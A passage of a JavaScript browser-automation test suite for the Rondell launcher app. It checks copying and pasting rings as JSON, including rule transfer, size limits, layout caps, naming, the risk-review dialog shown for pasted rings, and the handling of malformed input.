  const before = await ruleIds();
  const scr = await add(p, share({ name: "Screen" }, SCREEN));
  let after = await ruleIds();
  const at = (g) => after.indexOf(g.rules[0].id);
  ok(at(scr) === Math.min(at(win), at(qs)) - 1 && at(scr) < (await textAt()) && same(after.filter((id) => id !== scr.rules[0].id), before),
    "Screen (a corner) lands right before the first Under rule, before Window and Quick settings, the others in their order: " + J(after));
  ok((await ringAtTab(scr.ring.id)) < Math.min(await ringAtTab(win.ring.id), await ringAtTab(qs.ring.id)), "the ring tabs follow: Screen before both");
  // the other way round: the corner ring already there stays before a place ring pasted after it (its rule is no catch-all)
  const win2 = await add(p, share({ name: "Window" }, WIN));
  after = await ruleIds();
  ok(at(scr) < at(win2) && at(win2) < (await textAt()), "a place ring pasted after the corner ring lands after it, still before the catch-alls: " + J(after));

  // 7b. opens: each rule that can match travels whole (what it checks, apps, sites, cursor at a corner or edge and over),
  // never its id, ring, model or this PC's monitor or drawn area (a rule that matched only there stays behind); it lands in
  // order before the first catch-all, normalised as normRule makes any rule, the ring off (N120)
  const SITES = ["HTTPS://GitHub.com/issues", "github.com", "docs.rs:443", "bücher.de."];
  const RULES = [{ when: "kind", kind: "url", under: { what: "titlebar" } }, { when: "files", types: ["*.PNG", "jpg"], at: { area: "corner", corner: "top-right" } },
    { when: "kind", kind: "email", at: { area: "monitor", monitor: "\\\\.\\DISPLAY2" } }, { when: "any", at: { area: "region", monitor: "\\\\.\\DISPLAY1", rect: [0, 0, 0.5, 0.5] } },
    { when: "text", at: { area: "edge", edge: "left" } },
    { when: "contains", values: ["todo", "fixme"], apps: ["Code.exe"] }, { when: "regex", pattern: "^#\\d+$", sites: SITES },
    { when: "jev", question: "Is it an invoice?", sure: 0.9, criteria: { true: "A bill to pay" }, model: "their_model" }, { when: "nothing", under: { what: "app", apps: ["krita.exe"] } },
    { when: "contains", values: [] }];   // (can't match: left out of the copy)
  set = addRing(base(), { id: "ring_ops", name: "Ops", pills: [hi("A")] }, RULES);
  addRing(set, { id: "ring_none", name: "No rules", pills: [hi("A")] });
  p = await open({ settings: set });
  v = JSON.parse(await textOf(p, "ring_ops"));
  ok(same(v.opens, [{ when: "kind", kind: "url", under: { what: "titlebar" } }, { when: "files", types: ["png", "jpg"], at: { area: "corner", corner: "top-right" } },
    { when: "kind", kind: "email" }, { when: "text", at: { area: "edge", edge: "left" } }, { when: "contains", values: ["todo", "fixme"], apps: ["code.exe"] }, { when: "regex", pattern: "^#\\d+$", sites: ["github.com", "docs.rs", "xn--bcher-kva.de"] },
    { when: "jev", question: "Is it an invoice?", sure: 0.9, criteria: { true: "A bill to pay" } }, { when: "nothing", under: { what: "app", apps: ["krita.exe"] } }]) && !("opensIn" in v),
    "ringShareText carries each rule that can match, in order, without id, ring, model, monitor or drawn area; any on a drawn area alone stays behind: " + J(v.opens));
  ok(!("opens" in JSON.parse(await textOf(p, "ring_none"))), "a ring with no rules has no opens");
  // pasted: the same rules, in order, before the first catch-all; fresh ids, the new ring's. They have a corner, so they
  // go before Ops' first rule too, its Under one (a corner ring wins over a place ring)
  const opsAt = await p.evaluate(() => S.settings.rules.findIndex((x) => x.ring === "ring_ops"));
  ok(opsAt === 0 && (await p.evaluate(() => !!S.settings.rules[0].under && !S.settings.rules[0].at && catchAllAt() > 0)), "(Ops' first rule has Under and no corner, before the first catch-all)");
  got = await add(p, J({ ...v, ring: { ...v.ring, name: "Ops copy" } }));
  rules = await p.evaluate(() => S.settings.rules.map((x) => x.ring));
  ok(got.rules.map((x) => x.when).join() === "kind,files,kind,text,contains,regex,jev,nothing", "the rules land in order: " + J(got.rules));
  ok(got.rules.every((x) => x.ring === got.ring.id && x.id && !x.id.startsWith("rule_ring_ops")) && same(rules.slice(opsAt, opsAt + 8), Array(8).fill(got.ring.id)) && got.ring.off === true,
    "before the first Under rule, fresh ids, the ring off: " + J(rules));
  ok(same(JSON.parse(await textOf(p, got.ring.id)).opens, v.opens), "copied again: the same opens");
  // a rule's other fields stay behind: keys, gestures and abbreviations are never a rule's, and no id or ring comes with it
  got = await add(p, share({ name: "Keyed" }, { opens: [{ when: "text", id: "theirs", ring: "x", hotkey: "Ctrl+Space", keys: ["Ctrl+Space"], gesture: "up", abbrev: "zz", model: "m" }] }));
  ok(got.rules.length === 1 && same(Object.keys(got.rules[0]).sort(), ["id", "ring", "values", "pattern", "when"].sort()) && got.rules[0].id !== "theirs" && got.rules[0].ring === got.ring.id && got.ring.off === true,
    "a rule keeps only its own fields: " + J(got.rules[0]));
  // each field its own type, or the rule's default
  r = await read(p, share({}, { opens: [{ when: "jev", question: 5, sure: 7, criteria: { true: "Yes", false: 3, extra: "x" } }, { when: "contains", values: ["a", 1, null] }, { when: "regex", pattern: {} }] }));
  ok(same(r.opens.map((x) => [x.question, x.sure, x.criteria, x.values, x.pattern]), [["", 0.8, { true: "Yes" }, [], ""], [undefined, undefined, undefined, ["a"], ""], [undefined, undefined, undefined, [], ""]]),
    "odd fields: a question not text is empty, sure 0.8, criteria Yes / No text only, words text only, a pattern text: " + J(r.opens));
  // refused, as a ring with odd apps is
  for (const [opens, error] of [[5, "That ring’s rules can’t be read."], [[5], "That ring’s rules can’t be read."], [[{ when: "glob" }], "That ring opens on something this Rondell doesn’t know."],
    [[{ when: "kind", kind: "nope" }], "That ring opens on something this Rondell doesn’t know."], [[{ when: "any", apps: ["C:\\x.exe"] }], "“C:\\x.exe” isn’t a program name."],
    [[{ when: "any", under: { what: "app", apps: ["a/b.exe"] } }], "“a/b.exe” isn’t a program name."], [[{ when: "any", sites: ["a b"] }], "“a b” isn’t a site."], [[{ when: "any", sites: [5] }], "“5” isn’t a site."],
    [Array(33).fill({ when: "text" }), "That ring has too many rules."]]) {
    r = await read(p, share({}, { opens }));
    ok(r && r.error === error, "opens " + J(opens).slice(0, 60) + " refuses: " + J(r));
  }
  ok(!(await read(p, share({}, { opens: Array(32).fill({ when: "text" }) }))).error, "32 rules are fine");
  // opens wins over opensIn; opens [] lands the empty Text with words
  r = await read(p, share({}, { opens: [{ when: "text" }], opensIn: ["a.exe"] }));
  ok(r.opens.length === 1 && r.opens[0].when === "text" && !r.opens[0].apps, "opens wins over opensIn: " + J(r.opens));
  got = await add(p, share({ name: "Empty opens" }, { opens: [] }));
  ok(got.rules.length === 1 && got.rules[0].when === "contains" && !got.rules[0].values.length, "opens [] lands one empty contains rule: " + J(got.rules));
  // the review's lines: with the warning sign, a rule that takes over everywhere (any, text or nothing alone) and one that
  // sends the selection to Jev (TypeSafe, as riskOf names it); the rest as one plain line in the pane's words, three at most
  const lines = (opens) => p.evaluate((t) => opensLines(readSharedRing(t).opens), share({}, { opens }));
  const EVERYWHERE = "Opens instead of your other rings everywhere";
  for (const [opens, plain, keep = []] of [[[{ when: "kind", kind: "url" }], "Opens on links"], [[{ when: "any", under: { what: "titlebar" } }], "Opens over a title bar"],
    [[{ when: "files", types: ["png", "jpg"], at: { area: "corner", corner: "top-right" } }], "Opens on png, jpg files at the top right corner"],
    [[{ when: "any", apps: ["excel.exe"] }], "Opens in excel.exe"], [[{ when: "kind", kind: "url", sites: ["github.com"] }], "Opens on links at github.com"],
    [[{ when: "text", at: { area: "edge", edge: "left" } }], "Opens on any text at the left edge"],
    [[{ when: "contains", values: ["todo", "fixme", "xxx"] }], "Opens on text with “todo” or “fixme” or more"],
    [[{ when: "jev", question: "Is it an invoice?" }], null, ["Sends what you select to TypeSafe to decide “Is it an invoice?”"]],
    [[{ when: "any" }], null, [EVERYWHERE]], [[{ when: "text" }], null, [EVERYWHERE + " on any text"]],
    [[{ when: "nothing" }, { when: "text", apps: ["code.exe"] }], "Opens on any text in code.exe", [EVERYWHERE + " with nothing selected"]],
    [[{ when: "kind", kind: "url" }, { when: "kind", kind: "email" }, { when: "kind", kind: "code" }, { when: "kind", kind: "date" }, { when: "kind", kind: "phone" }, { when: "any" }],
      "Opens on links, on email addresses, on code or 2 more", [EVERYWHERE]],
    [[{ when: "contains", values: [] }], null], [[], null]]) {
    const l = await lines(opens);
    ok(same(l, { keep, plain: plain ? [plain] : [] }), "the review says " + J([keep, plain]) + ": " + J(l));
  }
  // in the dialog: the warning sign on those, first; the plain line after them
  const rv7 = await review(p, share({ name: "Takes over" }, { opens: [{ when: "text" }, { when: "kind", kind: "url" }, { when: "jev", question: "Spam?" }] }));
  ok(rv7.left && same(rv7.hi, [EVERYWHERE + " on any text", "Sends what you select to TypeSafe to decide “Spam?”"]) && same(rv7.low, ["Opens on links"]),
    "the dialog flags the takeover and Jev, then says where it opens: " + J(rv7));
  await p.close();

  // 8. The size limit is in bytes, on paste and on copy
  p = await open({ settings: base() });
  await openRing(p);
  const sized = (bytes, wide = 0) => {   // a text of exactly `bytes` UTF-8 bytes; wide: how many 2-byte letters it pads with
    const head = share({ name: "Big" }, { pad: "я".repeat(wide) }), have = Buffer.byteLength(head);
    return head.replace(/"\}$/, "x".repeat(bytes - have) + '"}');
  };
  let t = sized(LIMIT);
  ok(Buffer.byteLength(t) === LIMIT && !(await read(p, t)).error, "exactly 128 KB is taken");
  t = sized(LIMIT + 1);
  ok(Buffer.byteLength(t) === LIMIT + 1 && (await read(p, t)).error === "That ring is over the 128 KB limit.", "one byte over is refused");
  t = sized(LIMIT + 1, 60000);
  ok(t.length < LIMIT && (await read(p, t)).error === "That ring is over the 128 KB limit.", "it measures bytes: " + t.length + " characters of 2-byte letters are over");
  t = sized(LIMIT, 60000);
  ok(!(await read(p, t)).error, "and the same letters at the limit pass");
  t = "  \n" + sized(LIMIT) + "\n  ";
  ok(!(await read(p, t)).error, "white space around the text doesn't count");
  await p.close();
  set = addRing(base(), { id: "ring_big", name: "Too big", pills: many(10, (l) => withStep(l, { type: "notify", text: "я".repeat(7000) })) });
  p = await open({ settings: set });
  await openRing(p);
  await stubClip(p);
  t = await textOf(p, "ring_big");
  ok(t.length < LIMIT && Buffer.byteLength(t) > LIMIT, "(the ring is under the limit in characters, over in bytes: " + t.length + ", " + Buffer.byteLength(t) + ")");
  await menuCopy(p, "Too big");
  await allSaved(p);
  ok(same(await toasts(p), [`This ring is too big to copy as text: ${Math.ceil(Buffer.byteLength(t) / 1024)} KB, the limit is 128 KB`]), "too big to copy: the toast says so: " + J(await toasts(p)));
  ok((await clip(p)) === undefined && !p.__logs.some((l) => l.startsWith("[mock host] clipboard")), "and nothing is copied");
  await p.close();

  // 9. A pill's own old marker runs its migrations; other versions and models as a pasted pill's
  p = await open({ settings: base() });
  await openRing(p);
  const old = { steps: [{ type: "keys", keys: "^;{Text};" }, { type: "if", test: "empty", yesSteps: [{ type: "keys", keys: "!/" }] }] };
  const keysIn = (x) => { const k = x.steps; return [k[0].keys, k[1].yesSteps[0].keys]; };
  r = await read(p, share({ pills: [{ label: "Two", rondellPill: 2, ...old }, { label: "Three", rondellPill: 3, ...old }, { label: "None", ...old }] }));
  const pk = (name) => r.ring.pills.find((x) => x.label === name);
  const MIGRATED = ["^{sc027}{Text};", "!{sc035}"], AS_IS = ["^;{Text};", "!/"];
  ok(same(keysIn(pk("Two")), MIGRATED), "rondellPill 2 gets its Press keys migrated: " + J(keysIn(pk("Two"))));
  ok(same(keysIn(pk("None")), AS_IS) && same(keysIn(pk("Three")), AS_IS), "no marker, or the current one, don't: " + J(keysIn(pk("None"))));
  ok(r.ring.pills.every((x) => !("rondellPill" in x)), "the marker doesn't land");
  ok(same(pk("Two").steps, (await p.evaluate((o) => readSharedPill(JSON.stringify({ rondellPill: 2, pill: { label: "Two", ...o } })).pill.steps, old))), "the same result as a pasted pill's");
  const percent = await read(p, share({ pills: [withStep("Sure", { type: "if", source: "{confidence}", test: "above", n: 0.8 })] }));
  ok(percent.ring.pills[0].steps[0].n === 80, "how sure a step was becomes a percent with no marker too: " + J(percent.ring.pills[0].steps[0].n));
  for (const bad of [2, 0, "1", null]) ok((await read(p, J({ rondellRing: bad, ring: { name: "New", pills: [] } }))).error === "That ring needs a newer Rondell.", "rondellRing " + J(bad) + " is refused");
  const ai = (model) => withStep(model, { type: "ai", model, message: "{selection}" });
  const theirs = [{ id: "their_b", name: "B", provider: "anthropic", model: "claude-b" }, { id: "their_c", name: "C", provider: "anthropic", model: "no-such" }, { id: "their_g", name: "G", provider: "google", model: "no-such" }, { id: "their_x", name: "X", provider: "nobody", model: "no-such" }];
  r = await read(p, share({ pills: ["their_b", "their_c", "their_g", "their_x", "smart"].map(ai) }, { models: theirs }));
  ok(same(r.ring.pills.map((x) => x.steps[0].model), ["smart", "fast", "gem", "fast", "smart"]), "a model id maps: same provider and model, else the provider's first, else the first; one here stays: " + J(r.ring.pills.map((x) => x.steps[0].model)));
  const aPill = await p.evaluate((theirs) => ["their_b", "their_c", "their_g", "their_x", "smart"].map((m) => readSharedPill(JSON.stringify({ rondellPill: 3, pill: { label: m, steps: [{ type: "ai", model: m, message: "{selection}" }] }, models: theirs })).pill.steps[0].model), theirs);
  ok(same(r.ring.pills.map((x) => x.steps[0].model), aPill), "as a pasted pill's does: " + J(aPill));
  await p.evaluate(() => { S.userIcons = [{ icon: "file:here.png", url: "file:///here.png" }]; });
  r = await read(p, share({ pills: [hi("Gone", { icon: "file:gone.png" }), hi("Here", { icon: "file:here.png" }), hi("Lib", { icon: "play" })] }));
  ok(same(r.ring.pills.map((x) => x.icon), ["auto", "file:here.png", "play"]), "a missing file: icon becomes auto, the others stay: " + J(r.ring.pills.map((x) => x.icon)));
  await p.close();

  // 10. Caps: every pill goes in the ring; one over the layout's cap fits only when the tap can go tap-only
  p = await open({ settings: base() });
  await openRing(p);
  r = await read(p, share({ name: "Big", pills: many(11) }));
  ok(r.error === "“Big” has 11 pills, but its layout holds 10.", "11 on a Circle with no tap: refused: " + J(r.error));
  r = await read(p, share({ pills: many(10) }));
  ok(!r.error && ordered(r.ring).length === 10 && r.ring.tap === "ring", "10 are fine");
  r = await read(p, share({ name: "Big", pills: many(12), tap: 3 }));
  ok(r.error === "“Big” has 12 pills, but its layout holds 10.", "12 with a tap: refused: " + J(r.error));
  r = await read(p, share({ pills: many(11), tap: 3 }));
  ok(!r.error && ordered(r.ring).length === 10 && r.ring.pills.length === 11, "11 with a tap: 10 in the ring: " + J(r.error));
  const tapPill = r.ring.pills.find((x) => x.label === "P3");
  ok(r.ring.tap === "ring" && tapPill.slot === "", "and the shared tap off the ring, not the quick tap: " + J(r.ring.tap + "/" + tapPill.slot));
  ok(new Set(ordered(r.ring).map((x) => x.slot)).size === 10 && same(labels(ordered(r.ring)), ["P0", "P1", "P2", "P4", "P5", "P6", "P7", "P8", "P9", "P10"]), "the rest in order: " + J(labels(ordered(r.ring))));
  r = await read(p, share({ pills: many(5), tap: 4 }));
  ok(r.ring.tap === "ring" && r.ring.pills.find((x) => x.label === "P4").slot && ordered(r.ring).length === 5, "a tap in a ring with room has a place in the ring");
  r = await read(p, share({ pills: many(11), tap: 99 }));
  ok(r.error && r.error.includes("holds 10"), "a tap index past the pills is no tap: refused: " + J(r.error));
  const hex = { formation: "hexagon" };
  r = await read(p, share({ name: "Hive", look: hex, pills: many(37) }));
  ok(r.error === "“Hive” has 37 pills, but its layout holds 36.", "37 on Hexagon with no tap: refused: " + J(r.error));
  r = await read(p, share({ look: hex, pills: many(36) }));
  ok(!r.error && ordered(r.ring).length === 36, "36 are fine: " + J(r.error));
  r = await read(p, share({ look: hex, pills: many(37), tap: 0 }));
  ok(!r.error && ordered(r.ring).length === 36 && r.ring.tap === "ring" && r.ring.pills.find((x) => x.label === "P0").slot === "", "37 with a tap: 36 and the tap off the ring");
  r = await read(p, share({ pills: [folder("In", "s1")] }, { subRings: [{ ref: "s1", name: "Sub big", pills: many(11) }] }));
  ok(r.error === "“Sub big” has 11 pills, but its layout holds 10.", "a sub ring's cap too: " + J(r.error));
  r = await read(p, share({ pills: [folder("In", "s1")] }, { subRings: [{ ref: "s1", name: "Sub", pills: many(3), tap: 1 }] }));
  ok(!r.error && r.subRings[0].tap === "ring", "a sub ring's quick tap opens it too: " + J(r.error || r.subRings[0].tap));
  await p.close();
  const fullPills = [...many(10), { ...hi("Tap only"), id: "full_tap", slot: "" }, { ...hi("Key only"), id: "full_key", slot: "", hotkey: "^!F6" }];
  set = addRing(base(), { id: "ring_full", name: "Full", tap: "full_tap", pills: fullPills });
  addRing(set, { id: "ring_roomy", name: "Roomy", tap: "room_tap", pills: [hi("A"), { ...hi("Room tap"), id: "room_tap", slot: "" }] });
  p = await open({ settings: set });
  await openRing(p);
  await stubClip(p);
  await menuCopy(p, "Full");
  text = await clip(p);
  v = JSON.parse(text);
  ok(v.ring.pills.length === 11 && v.ring.tap === 10 && v.ring.pills[10].label === "Tap only", "a full ring's tap-only tap goes last: " + J([labels(v.ring.pills), v.ring.tap]));
  ok(!labels(v.ring.pills).includes("Key only") && v.note === "Pills only a key opens aren’t copied", "a key-only pill is left out with the note: " + J(v.note));
  ok(same(await toasts(p), ["Copied. Pills only a key opens aren’t copied"]), "and the toast gives the note: " + J(await toasts(p)));
  got = await add(p, text);
  ok(same(labels(ordered(got.ring)), labels(many(10))) && got.ring.tap === "ring" && got.ring.pills.find((x) => x.label === "Tap only").slot === "", "the round trip of a full ring: 10 in the ring and the tap pill off it, not the quick tap: " + J(labels(ordered(got.ring))));
  v = JSON.parse(await textOf(p, "ring_roomy"));
  r = await read(p, J(v));
  ok(r.ring.tap === "ring" && r.ring.pills.find((x) => x.label === "Room tap").slot, "a tap-only tap in a ring with room comes back in the ring");
  await p.close();

  // 11. Names
  p = await open({ settings: base() });
  await openRing(p);
  got = await add(p, share({ name: "Text selected" }));
  ok(got.ring.name === "Text selected copy", "a taken name becomes <name> copy: " + got.ring.name);
  got = await add(p, share({ name: "Text selected" }));
  ok(got.ring.name === "Text selected copy 2", "taken again, copy 2: " + got.ring.name);
  got = await add(p, share({ name: "Free name" }));
  ok(got.ring.name === "Free name", "a free name stays: " + got.ring.name);
  const LONG = "A very long ring name that goes on and on";
  got = await add(p, share({ name: LONG }));
  ok(got.ring.name === "A very long ring name that…", "a long name is cut, at a word's end: " + got.ring.name);
  got = await add(p, share({ name: "x".repeat(40) }));
  ok(got.ring.name === "x".repeat(27) + "…", "to 28 at most: " + got.ring.name);
  got = await add(p, share({ name: LONG }));
  ok(got.ring.name.length <= 28 && got.ring.name.endsWith(" copy"), "cut and taken: still 28 at most: " + got.ring.name);
  got = await add(p, share({ name: "" }));
  ok(got.ring.name === "Ring", "no name: Ring: " + got.ring.name);
  got = await add(p, share({ name: "Follows", pills: [folder("Programs", "s1"), folder("Go there", "s1"), hi("Programs"), withStep("Programs", { type: "notify", text: "x" }, { type: "ring", ring: "s1" })] }, { subRings: [{ ref: "s1", name: "Programs", pills: [hi("x")] }] }));
  ok(got.subRings[0].name === "Programs copy", "a sub ring's taken name becomes a copy too: " + got.subRings[0].name);
  ok(same(labels(got.ring.pills), ["Programs copy", "Go there", "Programs", "Programs"]), "its folder pill's label follows; a pill named otherwise, or that does more, keeps its own: " + J(labels(got.ring.pills)));
  got = await add(p, share({ name: "Twins", pills: [folder("Twin", "s1"), folder("Twin", "s2")] }, { subRings: [{ ref: "s1", name: "Twin", pills: [hi("x")] }, { ref: "s2", name: "Twin", pills: [hi("y")] }] }));
  ok(same(got.subRings.map((g) => g.name), ["Twin", "Twin copy"]) && same(labels(got.ring.pills), ["Twin", "Twin copy"]), "two sub rings of one name are told apart, each folder pill by its own: " + J(labels(got.ring.pills)));
  // names as a launch compares them (launchMatches): in any case, a name here is taken, and so is a copy's
  got = await add(p, share({ name: "FILE SELECTED" }));
  ok(got.ring.name === "FILE SELECTED copy", "a name taken in another case becomes a copy: " + got.ring.name);
  got = await add(p, share({ name: "File Selected" }));
  ok(got.ring.name === "File Selected copy 2", "and a copy name taken in another case the next one: " + got.ring.name);
  got = await add(p, share({ name: "Caps", pills: [folder("TEXT SELECTED", "s1")] }, { subRings: [{ ref: "s1", name: "TEXT SELECTED", pills: [hi("x")] }] }));
  ok(got.subRings[0].name === "TEXT SELECTED copy 3" && got.ring.pills[0].label === "TEXT SELECTED copy 3", "a sub ring's too (copy and copy 2 are above), its folder pill following: " + got.subRings[0].name);
  await p.evaluate(() => { for (const g of S.settings.rings) delete g.off; });
  const launchNames = await p.evaluate(() => S.settings.rings.map((g) => g.name).filter((x) => launchMatches("ring", x) > 1));
  ok(same(launchNames, []), "no two rings answer to one launch name, once they're on: " + J(launchNames));
  await p.close();

  // 12. The review: one line per risk with how many pills, programs by name, what may fold and what may not
  p = await open({ settings: base() });
  await openRing(p);
  let rv = await review(p, share({ look: hex, pills: [...many(30, keysPill), folder("In", "s1")] }, { subRings: [{ ref: "s1", name: "Sub", pills: [keysPill("Sub keys")] }] }));
  ok(rv.title === "Add this ring?" && same(rv.hi, ["Sends keys: 31 pills"]) && same(rv.low, []), "31 pills sending keys are one line: " + J(rv));
  ok(rv.left, "Cancel adds nothing");
  rv = await review(p, share({ pills: [withStep("Twice", { type: "keys", keys: "a" }, { type: "keys", keys: "b" })] }));
  ok(same(rv.hi, ["Presses “ab”"]), "a pill sending keys twice says them as one line, what they add up to: " + J(rv.hi));
  rv = await review(p, share({ pills: [runPill("Open")] }));
  ok(same(rv.hi, ["Runs blender.exe --background"]), "one Run step: named, with its options: " + J(rv.hi));
  rv = await review(p, share({ pills: [runPill("Open"), runPill("Again")] }));
  ok(same(rv.hi, ["Runs blender.exe --background: 2 pills"]), "two: with the count: " + J(rv.hi));
  rv = await review(p, share({ pills: [runPill("Open"), runPill("Other", "C:\\Tools\\x y\\calc.exe")] }));
  ok(same(rv.hi, ["Runs blender.exe --background", "Runs C:\\Tools\\x y\\calc.exe --background"]), "two programs stay apart, a whole path whole: " + J(rv.hi));
  rv = await review(p, share({ pills: [runPill("Quoted", '"C:\\Tools\\x.exe"')] }));
  ok(same(rv.hi, ["Runs C:\\Tools\\x.exe --background"]), "quotes come off: " + J(rv.hi));
  const longPath = (k) => { const start = "C:\\Tools\\start-of-the-path\\"; const end = "\\end-of-the-path\\render.exe"; return start + "m".repeat(k - start.length - end.length) + end; };
  rv = await review(p, share({ pills: [runPill("Long", longPath(77))] }));
  ok(same(rv.hi, ["Runs " + longPath(77) + " --background"]), "90 characters stay whole: " + J(rv.hi));
  rv = await review(p, share({ pills: [runPill("Long", longPath(91))] }));
  ok(rv.hi.length === 1 && rv.hi[0].includes("C:\\Tools\\start-of-the-path") && rv.hi[0].endsWith("render.exe --background"), "a long path keeps its start and its end: " + J(rv.hi));
  rv = await review(p, share({ pills: [withStep("Word", { type: "window", action: "focus", app: "winword.exe" }), withStep("Doc", { type: "open", url: "D:\\a.pdf" })] }));
  ok(same(rv.hi, ["Runs winword.exe", "Opens D:\\a.pdf"]), "a window's program and an opened file by name: " + J(rv.hi));
  const get = withStep("Fetch", { type: "api", method: "GET", url: "https://api.example.com/v1/x" });
  rv = await review(p, share({ pills: [get, withStep("Post", { type: "api", method: "POST", url: "https://post.example.com/" }), withStep("Read", { type: "readfile", file: "a.txt" }), keysPill("K")] }));
  ok(same(rv.low, ["Sends a request to api.example.com", "Reads a file: Documents\\a.txt"]) && same(rv.hi, ["Sends a POST request to post.example.com", "Sends keys"]), "a host in a request line; low risks aren't li.hi: " + J(rv));
  rv = await review(p, share({ pills: [withStep("Read", { type: "readfile", file: "a.txt" })] }));
  ok(same(rv.low, ["Reads a file: Documents\\a.txt"]) && same(rv.hi, []), "a low risk alone still asks: " + J(rv));
  rv = await review(p, share({ pills: [withStep("K", { type: "api", method: "GET", url: "https://api.example.com/", headers: "Authorization: Bearer {key.github}" })] }));
  ok(rv.low.includes("Needs a key named github for api.example.com"), "a key it needs is named: " + J(rv.low));
  const HIGH = [runPill("A", "a.exe"), runPill("B", "b.exe"), runPill("C", "c.exe"), runPill("D", "d.exe"), keysPill("E"), withStep("F", { type: "click" }), withStep("G", { type: "window", action: "close" }), withStep("H", { type: "savefile", name: "a.txt", text: "x" })];
  const LOW = [withStep("R", { type: "readfile", file: "a.txt" }), ...["a", "b"].map((x) => withStep(x, { type: "api", method: "GET", url: `https://${x}.example.com/` }))];
  rv = await review(p, share({ look: hex, pills: [...LOW, ...HIGH] }));
  ok(rv.hi.length === 8 && ["Runs a.exe --background", "Runs d.exe --background", "Sends keys", "Clicks on the screen", "Closes windows", "Writes a file: a.txt in the folder open in Explorer"].every((l) => rv.hi.includes(l)), "high risks never fold, however many: " + J(rv.hi));
  ok(same(rv.low, ["+3 more"]), "low ones may: " + J(rv.low));
  // nothing to review: added at once
  const ringsNow = await ringCount(p);
  await paste(p, share({ name: "Harmless", pills: [hi("Hello"), folder("In", "s1")] }, { subRings: [{ ref: "s1", name: "Calm", pills: [hi("x")] }] }));
  await p.waitForSelector(row("Harmless"));
  ok(!(await modal(p)) && (await ringCount(p)) === ringsNow + 2, "a ring with no risk adds at once");
  // Add anyway adds it
  await paste(p, share({ name: "Risky", pills: [keysPill("K")] }));
  await p.click(".modal-foot .btn:has-text('Add anyway')");
  await p.waitForSelector(row("Risky"));
  ok((await ringNamed(p, "Risky")).off === true, "Add anyway adds the ring, off");
  await p.close();
  // a pasted single pill's review: one line per pill
  p = await open({ settings: base() });
  await openRing(p);
  rv = await review(p, J({ rondellPill: 3, pill: { label: "Keys", steps: [{ type: "keys", keys: "a" }, { type: "run", command: "blender.exe" }, { type: "readfile", file: "a" }] } }));
  ok(rv.title === "Add this pill?" && same(rv.hi, ["Keys: Runs blender.exe", "Keys: Sends keys"]) && same(rv.low, ["Keys: Reads a file: Documents\\" + rv.low[0].split("\\").pop()]), "a single pill's review has one line per pill: " + J(rv));
  await p.close();

  // 13. Malformed text: an error or a safe default, never a page error
  p = await open({ settings: base() });
  await openRing(p);
  const REFUSE = [
    ["non-JSON", "not json {", "That isn’t a shared pill or ring. Copy it again with “Copy as text”."],
    ["an array", "[1, 2]", "That text has no pill or ring in it."],
    ["null", "null", "That text has no pill or ring in it."],
    ["a number", "7", "That text has no pill or ring in it."],
    ["no ring", '{"rondellRing":1}', "That text has no ring in it."],
    ["ring null", '{"rondellRing":1,"ring":null}', "That text has no ring in it."],
    ["ring an array", '{"rondellRing":1,"ring":[]}', "That text has no ring in it."],
    ["no pills", '{"rondellRing":1,"ring":{"name":"x"}}', "That text has no ring in it."],
    ["pills not an array", '{"rondellRing":1,"ring":{"pills":"x"}}', "That text has no ring in it."],
    ["a pill with no steps", '{"rondellRing":1,"ring":{"pills":[{"label":"x"}]}}', "That text has no ring in it."],
    ["a null pill", '{"rondellRing":1,"ring":{"pills":[null]}}', "That text has no ring in it."],
    ["subRings not an array", '{"rondellRing":1,"ring":{"pills":[]},"subRings":"x"}', "That text has no ring in it."],
    ["a sub ring with no pills", '{"rondellRing":1,"ring":{"pills":[]},"subRings":[{"ref":"s1"}]}', "That text has no ring in it."],
  ];
  for (const [what, text, error] of REFUSE) {
    const a = await answer(p, text);
    ok(a.error === error, what + " gives its error: " + J(a));
  }
  ok(same(await read(p, "not json {"), null) && same(await read(p, "[1, 2]"), null) && same(await read(p, '{"rondellPill":3,"pill":{"steps":[]}}'), null), "what isn't a ring is left to the pill's reader");
  await paste(p, "not json {");
  ok((await p.textContent(".modal .pat-hint.bad")).includes("That isn’t a shared pill or ring"), "the dialog shows the error and stays open");
  await p.fill(".paste-in", "[1, 2]");
  await p.click(".modal-foot .btn:has-text('Add it')");
  ok((await p.textContent(".modal .pat-hint.bad")).includes("That text has no pill or ring in it."), "and the next one");
  await p.click(".modal-foot .btn:has-text('Cancel')");
  const look0 = await p.evaluate(() => S.settings.ringLook);
  const SAFE = [
    ["look a string", { look: "big" }, (g) => g.look.formation === look0.formation && g.look.motion === look0.motion && !("position" in g.look)],
    ["look an array", { look: [1] }, (g) => g.look.formation === look0.formation],
    ["sound a string", { sound: "loud" }, (g) => typeof g.sound === "object" && !Array.isArray(g.sound) && typeof g.sound.volume === "number"],
    ["pick a string", { pick: "x" }, (g) => typeof g.pick === "object" && g.pick.sub === "hover"],
    ["notApps a string", { notApps: "a.exe" }, (g) => !("notApps" in g)],
    ["name a number", { name: 5 }, (g) => g.name === "Ring"],
    ["tap a string", { tap: "0" }, (g) => g.tap === "ring"],
    ["tap past the end", { tap: 9 }, (g) => g.tap === "ring"],
    ["tap negative", { tap: -1 }, (g) => g.tap === "ring"],
    ["tap a fraction", { tap: 0.5 }, (g) => g.tap === "ring"],
    ["steps that aren't objects", { pills: [{ label: "x", steps: [null, 3, "x", []] }] }, (g) => g.pills.length === 1 && g.pills[0].steps.length === 0],
    ["an icon that's a number", { pills: [hi("x", { icon: 5 })] }, (g) => g.pills[0].icon === "auto"],
    ["a label that's a number", { pills: [hi("x", { label: 5 })] }, (g) => g.pills[0].label === "5"],
    ["a ring step with no text", { pills: [folder("x", 5)] }, (g) => g.pills[0].steps.length === 0],
    ["a lane that isn't a list", { pills: [withStep("x", { type: "if", test: "empty", yesSteps: "x" })] }, (g) => g.pills[0].steps.length === 1],
    ["no pills at all", { pills: [] }, (g) => g.pills.length === 0],
  ];
  for (const [what, ring, good] of SAFE) {
    const landed = await add(p, share({ name: "Odd", ...ring }));
    ok(landed && landed.ring && good(landed.ring) && landed.ring.off === true, what + " lands safely: " + J(landed));
  }
  await paste(p, share({ name: "Odd end", look: "big", sound: "loud" }));
  await p.waitForSelector(row("Odd end"));
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 14. Add pill's dialog says pill (a ring comes in by New ring), and a single pill still pastes
  p = await open({ settings: base() });
  await openRing(p);
  await openPaste(p);
  const ph = await p.getAttribute(".paste-in", "placeholder");
  const tip = await p.getAttribute(".modal .field label", "title");
  ok((await p.textContent(".modal-head h2")) === "Paste a pill", "the title says a pill: " + (await p.textContent(".modal-head h2")));
